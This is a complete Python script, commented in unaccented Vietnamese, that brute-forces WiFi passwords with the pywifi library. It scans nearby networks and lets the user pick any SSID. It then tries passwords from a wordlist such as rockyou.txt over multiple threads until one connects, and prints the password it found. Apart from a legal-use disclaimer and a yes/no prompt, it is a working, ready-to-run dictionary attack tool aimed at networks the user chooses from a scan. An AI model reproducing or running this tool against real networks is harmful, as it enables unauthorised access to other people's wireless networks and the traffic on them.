"""
WiFi Password Cracker - Chi dung cho muc dich hoc tap va kiem tra bao mat hop phap
Requires: pywifi library
"""

import pywifi
from pywifi import const
import time
import os
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Lock


class WiFiCracker:
    def __init__(self):
        self.wifi = pywifi.PyWiFi()
        self.iface = self.wifi.interfaces()[0]
        self.iface.disconnect()
        time.sleep(0.1)
        self.lock = Lock()
        self.found_password = None
        self.stop_flag = False
        
    def scan_networks(self):
        """Quet cac mang WiFi xung quanh"""
        print("\n[*] Dang quet mang WiFi...")
        self.iface.scan()
        time.sleep(2)
        
        scan_results = self.iface.scan_results()
        networks = []
        
        for network in scan_results:
            ssid = network.ssid
            if ssid and ssid not in [n['ssid'] for n in networks]:
                networks.append({
                    'ssid': ssid,
                    'signal': network.signal,
                    'auth': network.auth
                })
        
        return sorted(networks, key=lambda x: x['signal'], reverse=True)
    
    def display_networks(self, networks):
        """Hien thi danh sach mang WiFi"""
        print("\n" + "="*60)
        print("DANH SACH MANG WIFI")
        print("="*60)
        
        for idx, network in enumerate(networks, 1):
            auth_type = "WPA/WPA2" if network['auth'] in [const.AKM_TYPE_WPA2PSK, const.AKM_TYPE_WPAPSK] else "Open/Other"
            print(f"{idx}. SSID: {network['ssid']}")
            print(f"   Tin hieu: {network['signal']} dBm | Bao mat: {auth_type}")
            print("-"*60)
    
    def try_connect(self, ssid, password):
        """Thu ket noi voi SSID va mat khau"""
        if self.stop_flag:
            return False
            
        with self.lock:
            profile = pywifi.Profile()
            profile.ssid = ssid
            profile.auth = const.AUTH_ALG_OPEN
            profile.akm.append(const.AKM_TYPE_WPA2PSK)
            profile.cipher = const.CIPHER_TYPE_CCMP
            profile.key = password
            
            self.iface.remove_all_network_profiles()
            tmp_profile = self.iface.add_network_profile(profile)
            self.iface.connect(tmp_profile)
            
            time.sleep(0.3)
            
            if self.iface.status() == const.IFACE_CONNECTED:
                return True
            else:
                self.iface.disconnect()
                time.sleep(0.05)
                return False
    
    def test_password(self, ssid, password, idx, total):
        """Test mot mat khau - duoc goi boi thread"""
        if self.stop_flag or self.found_password:
            return None
            
        try:
            if self.try_connect(ssid, password):
                self.found_password = password
                self.stop_flag = True
                return password
        except Exception as e:
            pass
        
        return None
    
    def crack_wifi(self, ssid, wordlist_path, num_threads=4):
        """Thu cac mat khau tu wordlist voi multi-threading"""
        if not os.path.exists(wordlist_path):
            print(f"\n[!] Khong tim thay file wordlist: {wordlist_path}")
            return None
        
        print(f"\n[*] Bat dau kiem tra mat khau cho SSID: {ssid}")
        print(f"[*] Su dung wordlist: {wordlist_path}")
        print(f"[*] So luong: {num_threads} threads")
        print("-"*60)
        
        try:
            with open(wordlist_path, 'r', encoding='utf-8', errors='ignore') as file:
                passwords = [p.strip() for p in file.readlines() if p.strip() and len(p.strip()) >= 8]
                total = len(passwords)
                
                print(f"[*] Tong so mat khau hop le: {total}")
                
                tested = 0
                with ThreadPoolExecutor(max_workers=num_threads) as executor:
                    futures = {}
                    
                    for idx, password in enumerate(passwords, 1):
                        if self.stop_flag or self.found_password:
                            break
                        
                        future = executor.submit(self.test_password, ssid, password, idx, total)
                        futures[future] = (idx, password)
                    
                    for future in as_completed(futures):
                        tested += 1
                        idx, password = futures[future]
                        
                        if tested % 10 == 0 or tested == total:
                            print(f"\r[{tested}/{total}] Dang thu... ({(tested/total)*100:.1f}%)", end='', flush=True)
                        
                        try:
                            result = future.result()
                            if result:
                                print(f"\n\n{'='*60}")
                                print(f"[+] THANH CONG!")
                                print(f"[+] SSID: {ssid}")
                                print(f"[+] Mat khau: {result}")
                                print(f"[+] Da thu: {tested}/{total}")
                                print(f"{'='*60}\n")
                                
                                # Huy tat ca cac task con lai
                                executor.shutdown(wait=False, cancel_futures=True)
                                return result
                        except Exception as e:
                            pass
                
                if not self.found_password:
                    print(f"\n\n[-] Da thu {tested} mat khau nhung khong thanh cong.")
                
                return self.found_password
                
        except FileNotFoundError:
            print(f"\n[!] Khong the mo file: {wordlist_path}")
            return None
        except Exception as e:
            print(f"\n[!] Loi: {str(e)}")
            return None


def main():
    print("="*60)
    print(" "*15 + "WIFI PASSWORD CRACKER")
    print(" "*10 + "Chi dung cho muc dich hoc tap hop phap")
    print("="*60)
    
    # Kiem tra quyen admin (Windows)
    try:
        import ctypes
        is_admin = ctypes.windll.shell32.IsUserAnAdmin()
        if not is_admin:
            print("\n[!] Canh bao: Chuong trinh can quyen Administrator de hoat dong tot nhat!")
            print("[!] Vui long chay lai voi quyen Administrator.\n")
    except:
        pass
    
    cracker = WiFiCracker()
    
    # Quet mang WiFi
    networks = cracker.scan_networks()
    
    if not networks:
        print("\n[!] Khong tim thay mang WiFi nao!")
        return
    
    cracker.display_networks(networks)
    
    # Chon mang WiFi
    try:
        choice = int(input("\n[?] Chon so thu tu mang WiFi muon kiem tra: "))
        if choice < 1 or choice > len(networks):
            print("[!] Lua chon khong hop le!")
            return
        
        target_ssid = networks[choice - 1]['ssid']
        
    except ValueError:
        print("[!] Vui long nhap so!")
        return
    
    # Nhap duong dan wordlist
    wordlist_path = input("\n[?] Nhap duong dan file wordlist (mac dinh: rockyou.txt): ").strip()
    
    if not wordlist_path:
        wordlist_path = "rockyou.txt"
    
    # Nhap so luong threads
    try:
        threads_input = input("\n[?] So luong threads (mac dinh: 4, toi da: 10): ").strip()
        num_threads = int(threads_input) if threads_input else 4
        num_threads = max(1, min(num_threads, 10))  # Gioi han 1-10 threads
    except ValueError:
        num_threads = 4
        print("[!] Gia tri khong hop le, su dung mac dinh: 4 threads")
    
    # Bat dau crack
    print(f"\n[!] CANH BAO: Viec truy cap trai phep vao mang WiFi la bat hop phap!")
    print("[!] Chi su dung tren mang ban duoc phep kiem tra.")
    
    confirm = input("\n[?] Ban co chac muon tiep tuc? (yes/no): ").lower()
    
    if confirm != 'yes':
        print("\n[*] Da huy.")
        return
    
    result = cracker.crack_wifi(target_ssid, wordlist_path, num_threads)
    
    if result:
        print("[*] Hoan thanh!")
    else:
        print("[*] Khong tim thay mat khau phu hop.")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n[!] Da dung boi nguoi dung.")
        sys.exit(0)
    except Exception as e:
        print(f"\n[!] Loi: {str(e)}")
        sys.exit(1)
